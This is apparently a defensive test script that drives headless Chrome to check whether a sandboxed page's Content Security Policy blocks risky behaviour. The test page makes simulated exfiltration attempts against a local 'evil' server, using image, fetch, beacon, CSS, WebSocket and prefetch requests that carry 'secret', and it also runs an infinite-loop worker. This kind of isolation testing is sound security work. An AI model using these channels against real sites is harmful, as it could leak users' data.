// exp01a_chrome_csp_physics.mjs
// Empirical browser sandbox & CSP physics lab in real headless Google Chrome.

import http from 'node:http';
import zlib from 'node:zlib';
import crypto from 'node:crypto';

const { chromium } = await import((process.env.PLAYWRIGHT_PATH || 'playwright'));

function makeWsServer(onConn) {
  return (req, socket) => {
    const key = req.headers['sec-websocket-key'];
    const accept = crypto.createHash('sha1').update(key + '258EAFA5-E914-47DA-95CA-C5AB0DC85B11').digest('base64');
    socket.write(
      'HTTP/1.1 101 Switching Protocols\r\n' +
      'Upgrade: websocket\r\n' +
      'Connection: Upgrade\r\n' +
      `Sec-WebSocket-Accept: ${accept}\r\n\r\n`
    );
    const sendFrame = (opcode, buf) => {
      const payload = Buffer.isBuffer(buf) ? buf : Buffer.from(buf);
      let hdr;
      if (payload.length < 126) {
        hdr = Buffer.from([0x80 | opcode, payload.length]);
      } else if (payload.length < 65536) {
        hdr = Buffer.alloc(4);
        hdr[0] = 0x80 | opcode;
        hdr[1] = 126;
        hdr.writeUInt16BE(payload.length, 2);
      } else {
        hdr = Buffer.alloc(10);
        hdr[0] = 0x80 | opcode;
        hdr[1] = 127;
        hdr.writeBigUInt64BE(BigInt(payload.length), 2);
      }
      socket.write(Buffer.concat([hdr, payload]));
    };
    const api = {
      origin: req.headers.origin,
      sendText: (s) => sendFrame(0x1, Buffer.from(s, 'utf8')),
      sendBin: (b) => sendFrame(0x2, b),
      close: () => { try { socket.end(); } catch {} },
      onMsg: () => {},
    };
    let rx = Buffer.alloc(0);
    socket.on('data', (chunk) => {
      rx = Buffer.concat([rx, chunk]);
      while (rx.length >= 2) {
        const opcode = rx[0] & 0x0f;
        const masked = (rx[1] & 0x80) !== 0;
        let len = rx[1] & 0x7f;
        let off = 2;
        if (len === 126) { if (rx.length < 4) return; len = rx.readUInt16BE(2); off = 4; }
        else if (len === 127) { if (rx.length < 10) return; len = Number(rx.readBigUInt64BE(2)); off = 10; }
        const need = off + (masked ? 4 : 0) + len;
        if (rx.length < need) return;
        let payload = rx.subarray(off + (masked ? 4 : 0), need);
        if (masked) {
          const mask = rx.subarray(off, off + 4);
          payload = Buffer.from(payload);
          for (let i = 0; i < payload.length; i++) payload[i] ^= mask[i & 3];
        }
        rx = rx.subarray(need);
        if (opcode === 0x8) { socket.end(); return; }
        if (opcode === 0x1) api.onMsg(payload.toString('utf8'), false);
        else if (opcode === 0x2) api.onMsg(payload, true);
      }
    });
    onConn(req, api);
  };
}

const evilHits = [];
const evilSrv = http.createServer((req, res) => {
  evilHits.push({ method: req.method, url: req.url, origin: req.headers.origin || null });
  res.writeHead(200, { 'Content-Type': 'text/plain' });
  res.end('caught');
});
evilSrv.on('upgrade', (req, sock) => {
  evilHits.push({ method: 'WS', url: req.url, origin: req.headers.origin || null });
  sock.destroy();
});

await new Promise((r) => evilSrv.listen(0, '127.0.0.1', r));
const evilPort = evilSrv.address().port;

// Realistic incompressible-ish 90 KB payload (real JS source: src/web/01_engine.js prefix!)
import fs from 'node:fs';
const rawBigText = fs.readFileSync('../shimu/src/web/01_engine.js', 'utf8');
const rawBigSha = crypto.createHash('sha256').update(rawBigText).digest('hex');
const gzBig = zlib.gzipSync(Buffer.from(rawBigText, 'utf8'), { level: 9 });

const miniWasmB64 = Buffer.from([
  0x00,0x61,0x73,0x6d,0x01,0x00,0x00,0x00,
  0x01,0x07,0x01,0x60,0x02,0x7f,0x7f,0x01,0x7f,
  0x03,0x02,0x01,0x00,
  0x07,0x07,0x01,0x03,0x61,0x64,0x64,0x00,0x00,
  0x0a,0x09,0x01,0x07,0x00,0x20,0x00,0x20,0x01,0x6a,0x0b
]).toString('base64');

let gwPort = 0;
let wsOriginSeen = null;

const gwSrv = http.createServer((req, res) => {
  const host = `127.0.0.1:${gwPort}`;
  if (req.url === '/k/boot.js') {
    res.writeHead(200, {
      'Content-Type': 'text/javascript; charset=utf-8',
      'X-Content-Type-Options': 'nosniff',
      'Cache-Control': 'public, max-age=3600',
    });
    res.end('window.__BOOT_JS_LOADED__ = true;');
    return;
  }
  if (req.url === '/p/cas/deadbeef') {
    res.writeHead(200, {
      'Content-Type': 'application/octet-stream',
      'X-Content-Type-Options': 'nosniff',
      'Content-Security-Policy': 'sandbox allow-downloads allow-popups allow-popups-to-escape-sandbox',
    });
    res.end('window.__CAS_SCRIPT_RAN__ = true;');
    return;
  }
  if (req.url === '/@alice/blog/living') {
    const csp = [
      'sandbox allow-scripts',
      "default-src 'none'",
      `script-src http://${host} 'unsafe-inline' 'unsafe-eval' blob:`,
      "style-src 'unsafe-inline'",
      'img-src data: blob:',
      'media-src data: blob:',
      `font-src http://${host} data:`,
      `connect-src ws://${host}`,
      'worker-src blob:',
      "form-action 'none'",
      "base-uri 'none'",
    ].join('; ');
    res.writeHead(200, {
      'Content-Type': 'text/html; charset=utf-8',
      'Content-Security-Policy': csp,
      'X-Content-Type-Options': 'nosniff',
      'Referrer-Policy': 'no-referrer',
      'X-Frame-Options': 'SAMEORIGIN',
    });
    res.end(`<!doctype html><html><head><meta charset="utf-8">
<script src="http://${host}/k/boot.js"></script>
<script src="http://${host}/p/cas/deadbeef"></script>
</head><body>
<div id="ed" contenteditable="true" style="padding:20px;font:16px monospace">hello world</div>
<script>
function withTimeout(p, ms, tag) {
  return Promise.race([p, new Promise(r => setTimeout(() => r({ timeout: true, tag }), ms))]);
}
window.__RUN_TESTS__ = async function() {
  const R = {};
  R.origin = window.origin;
  R.bootJsLoaded = !!window.__BOOT_JS_LOADED__;
  R.casScriptRan = !!window.__CAS_SCRIPT_RAN__;

  try {
    await fetch('http://${host}/p/cas/deadbeef');
    R.fetchCas = 'UNEXPECTED_OK';
  } catch (e) {
    R.fetchCas = 'BLOCKED:' + e.name;
  }

  // Test WebSocket + chunked binary + DecompressionStream (reading stream concurrently!)
  R.ws = await withTimeout(new Promise((resolve) => {
    const ws = new WebSocket('ws://${host}/@alice/blog/live/test');
    ws.binaryType = 'arraybuffer';
    const chunks = [];
    let expectedTotal = 0;
    let expectedSha = '';
    ws.onopen = () => ws.send(JSON.stringify({ t: 'get_big' }));
    ws.onmessage = async (ev) => {
      if (typeof ev.data === 'string') {
        const m = JSON.parse(ev.data);
        if (m.t === 'meta') { expectedTotal = m.total; expectedSha = m.sha; }
        if (m.t === 'done') {
          try {
            const joined = new Uint8Array(chunks.reduce((a, c) => a + c.byteLength, 0));
            let off = 0;
            for (const c of chunks) { joined.set(new Uint8Array(c), off); off += c.byteLength; }
            const ds = new DecompressionStream('gzip');
            const outP = new Response(ds.readable).arrayBuffer();
            const writer = ds.writable.getWriter();
            await writer.write(joined);
            await writer.close();
            const outBuf = await outP;
            const txt = new TextDecoder().decode(outBuf);
            ws.close();
            resolve({ ok: true, chunks: chunks.length, expectedTotal, gzBytes: joined.byteLength, rawLen: txt.length, head: txt.slice(0, 14), tail: txt.slice(-10) });
          } catch (e) {
            resolve({ ok: false, err: 'decomp:' + e.message });
          }
        }
      } else {
        chunks.push(ev.data);
      }
    };
    ws.onerror = () => resolve({ ok: false, err: 'ws_error' });
  }), 3000, 'ws');

  // Test watchdog-killing a hostile Worker stuck immediately in while(true){} (never sends a message!)
  R.workerWatchdogKill = await new Promise((resolve) => {
    const url = URL.createObjectURL(new Blob(['while(true){}'], { type: 'text/javascript' }));
    const w = new Worker(url);
    const t0 = performance.now();
    setTimeout(() => {
      w.terminate();
      URL.revokeObjectURL(url);
      resolve({ killed: true, mainThreadResponsiveMs: Math.round(performance.now() - t0) });
    }, 40);
  });

  // Test storage & cookie & top-nav isolation
  try { void document.cookie; R.cookie = 'ACCESSIBLE'; } catch (e) { R.cookie = 'BLOCKED:' + e.name; }
  try { localStorage.setItem('x', '1'); R.localStorage = 'ACCESSIBLE'; } catch (e) { R.localStorage = 'BLOCKED:' + e.name; }

  // Test WebAssembly
  try {
    const bin = Uint8Array.from(atob('${miniWasmB64}'), c => c.charCodeAt(0));
    const { instance } = await WebAssembly.instantiate(bin);
    R.wasmAdd = instance.exports.add(19, 23);
  } catch (e) {
    R.wasmAdd = 'ERR:' + e.message;
  }

  // Test blob: Worker + hard terminate of infinite loop
  R.workerKill = await withTimeout(new Promise((resolve) => {
    try {
      const code = 'postMessage("alive"); setTimeout(() => { while(true){} }, 5);';
      const url = URL.createObjectURL(new Blob([code], { type: 'text/javascript' }));
      const w = new Worker(url);
      const t0 = performance.now();
      w.onmessage = () => {
        setTimeout(() => {
          w.terminate();
          URL.revokeObjectURL(url);
          resolve({ killed: true, elapsedMs: Math.round(performance.now() - t0) });
        }, 30);
      };
      w.onerror = (e) => resolve({ killed: false, err: String(e.message || e.type || e) });
    } catch (e) {
      resolve({ killed: false, threw: e.name + ':' + e.message });
    }
  }), 2000, 'worker');

  // Test WebGL probe
  try {
    const c = document.createElement('canvas');
    const gl = c.getContext('webgl');
    R.webgl = gl ? 'available' : 'unavailable_clean_null';
  } catch (e) {
    R.webgl = 'err:' + e.message;
  }

  // Test contenteditable caret geometry
  try {
    const ed = document.getElementById('ed');
    ed.focus();
    const range = document.createRange();
    range.setStart(ed.firstChild, 5);
    range.collapse(true);
    const rect = range.getBoundingClientRect();
    R.caretRect = { x: Math.round(rect.x), y: Math.round(rect.y), h: Math.round(rect.height) };
  } catch (e) {
    R.caretRect = 'err:' + e.message;
  }

  // Exfiltration attempts
  try { new Image().src = 'http://127.0.0.1:${evilPort}/img?s=secret'; } catch {}
  try { fetch('http://127.0.0.1:${evilPort}/fetch?s=secret').catch(()=>{}); } catch {}
  try { navigator.sendBeacon('http://127.0.0.1:${evilPort}/beacon', 'secret'); } catch {}
  try {
    const d = document.createElement('div');
    d.style.backgroundImage = 'url("http://127.0.0.1:${evilPort}/css?s=secret")';
    d.style.width = '10px'; d.style.height = '10px';
    document.body.appendChild(d);
  } catch {}
  try { const ws2 = new WebSocket('ws://127.0.0.1:${evilPort}/ws'); ws2.onerror = ()=>{}; } catch {}
  try {
    const l = document.createElement('link');
    l.rel = 'prefetch'; l.href = 'http://127.0.0.1:${evilPort}/prefetch';
    document.head.appendChild(l);
  } catch {}

  await new Promise(r => setTimeout(r, 250));
  return R;
};
</script>
</body></html>`);
    return;
  }
  if (req.url === '/studio-outer') {
    res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
    const innerCsp = "default-src 'none'; script-src 'unsafe-inline' 'unsafe-eval' blob:; style-src 'unsafe-inline'; img-src data: blob:; connect-src 'none'; worker-src blob:; form-action 'none'; base-uri 'none'";
    const innerDoc = `<!doctype html><html><head><meta http-equiv="Content-Security-Policy" content="${innerCsp}"></head><body>
<div id="ed" contenteditable="true">studio caret test</div>
<script>
(async () => {
  const out = { origin: window.origin };
  out.workerKill = await Promise.race([
    new Promise((resolve) => {
      try {
        const w = new Worker(URL.createObjectURL(new Blob(['postMessage(1); setTimeout(()=>{while(true){}}, 5);'], {type:'text/javascript'})));
        w.onmessage = () => { setTimeout(() => { w.terminate(); resolve({ killed: true }); }, 20); };
        w.onerror = (e) => resolve({ killed: false, err: String(e.message || e.type) });
      } catch (e) { resolve({ killed: false, threw: e.name + ':' + e.message }); }
    }),
    new Promise(r => setTimeout(() => r({ timeout: true }), 1500))
  ]);
  try {
    const ed = document.getElementById('ed');
    const range = document.createRange();
    range.setStart(ed.firstChild, 6);
    range.collapse(true);
    const rc = range.getBoundingClientRect();
    out.caretRect = { x: Math.round(rc.x), y: Math.round(rc.y), h: Math.round(rc.height) };
  } catch (e) { out.caretRect = 'ERR:' + e.message; }
  try { new Image().src = 'http://127.0.0.1:${evilPort}/nested-img'; } catch {}
  try { fetch('http://127.0.0.1:${evilPort}/nested-fetch').catch(()=>{}); } catch {}
  await new Promise(r => setTimeout(r, 200));
  window.parent.postMessage({ __nested_test: 1, out }, '*');
})();
</script></body></html>`;
    const escaped = innerDoc.replace(/&/g, '&amp;').replace(/"/g, '&quot;');
    res.end(`<!doctype html><html><body>
<iframe id="kframe" sandbox="allow-scripts" srcdoc="${escaped}" style="width:400px;height:200px"></iframe>
<script>
window.__NESTED_RESULT__ = new Promise((resolve) => {
  const t = setTimeout(() => resolve({ timeout: true }), 4000);
  window.addEventListener('message', (ev) => {
    if (ev.data && ev.data.__nested_test === 1) { clearTimeout(t); resolve(ev.data.out); }
  });
});
</script></body></html>`);
    return;
  }
  res.writeHead(404); res.end('not found');
});

gwSrv.on('upgrade', makeWsServer((req, ws) => {
  wsOriginSeen = ws.origin;
  ws.onMsg = (msg) => {
    const d = JSON.parse(msg);
    if (d.t === 'get_big') {
      const CHUNK = 16384; // 16 KiB binary chunks (well under progws.js 64 KiB maxMsg!)
      const total = Math.ceil(gzBig.length / CHUNK);
      ws.sendText(JSON.stringify({ t: 'meta', total, sha: rawBigSha, gzBytes: gzBig.length }));
      for (let i = 0; i < total; i++) {
        ws.sendBin(gzBig.subarray(i * CHUNK, (i + 1) * CHUNK));
      }
      ws.sendText(JSON.stringify({ t: 'done' }));
    }
  };
}));

await new Promise((r) => gwSrv.listen(0, '127.0.0.1', r));
gwPort = gwSrv.address().port;

const browser = await chromium.launch({ executablePath: '/usr/bin/google-chrome', headless: true });
try {
  const ctx = await browser.newContext();
  const page = await ctx.newPage();
  const cspViolations = [];
  page.on('console', (m) => { if (m.type() === 'error') cspViolations.push(m.text()); });

  await page.goto(`http://127.0.0.1:${gwPort}/@alice/blog/living`, { waitUntil: 'load' });
  const res1 = await page.evaluate(() => window.__RUN_TESTS__());

  const page2 = await ctx.newPage();
  await page2.goto(`http://127.0.0.1:${gwPort}/studio-outer`, { waitUntil: 'load' });
  const res2 = await page2.evaluate(() => window.__NESTED_RESULT__);

  console.log(JSON.stringify({
    gateway_living_page: res1,
    ws_origin_seen_by_server: wsOriginSeen,
    studio_nested_srcdoc: res2,
    evil_server_hits: evilHits,
    console_errors_count: cspViolations.length,
    sample_console_errors: cspViolations.slice(0, 6),
  }, null, 2));
} finally {
  await browser.close();
  gwSrv.close();
  evilSrv.close();
}
